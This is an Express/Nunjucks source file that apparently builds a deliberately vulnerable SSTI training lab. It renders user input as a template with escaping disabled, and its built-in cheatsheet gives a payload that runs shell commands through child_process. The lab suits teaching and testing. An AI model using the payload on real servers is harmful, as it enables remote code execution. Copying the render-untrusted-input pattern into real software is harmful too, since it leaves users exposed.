import express from 'express';
import nunjucks from 'nunjucks';

const app = express();
app.use(express.urlencoded({ extended: false }));

const TITLE = 'SSTI Lab — Nunjucks (Node.js)';
const CHEATSHEET = [
  'Probe:   {{ 7*7 }}  -> 49',
  "Execute: {{ range.constructor(\"return global.process.mainModule.require('child_process').execSync('id').toString()\")() }}",
  'Globals: {{ [].constructor.constructor("return global")() }}',
  'Filter:  {{ "hello" | upper }}',
].join('\n');

function esc(s) {
  return (s ?? '').replace(/&/g, '&amp;').replace(/</g, '&lt;')
                  .replace(/>/g, '&gt;').replace(/"/g, '&quot;');
}

function page(payload, resultBlock) {
  return `<!DOCTYPE html>
<html><head><title>${TITLE}</title></head><body>
<h1>${TITLE}</h1>
<form method="POST" action="/">
  <textarea name="payload" rows="6" cols="80">${esc(payload)}</textarea><br><br>
  <input type="submit" value="Render">
</form>
${resultBlock}
<hr><h2>Cheatsheet</h2><pre>${esc(CHEATSHEET)}</pre>
</body></html>`;
}

nunjucks.configure({ autoescape: false });

app.get('/', (_req, res) => {
  res.send(page('{{ 7*7 }}', ''));
});

app.post('/', (req, res) => {
  const payload = req.body.payload ?? '';
  let block;
  try {
    const result = nunjucks.renderString(payload, {});
    block = `<h2>Result</h2><pre>${esc(result)}</pre>`;
  } catch (e) {
    block = `<h2>Error</h2><pre>${esc(e.message)}</pre>`;
  }
  res.send(page(payload, block));
});

app.listen(8080);
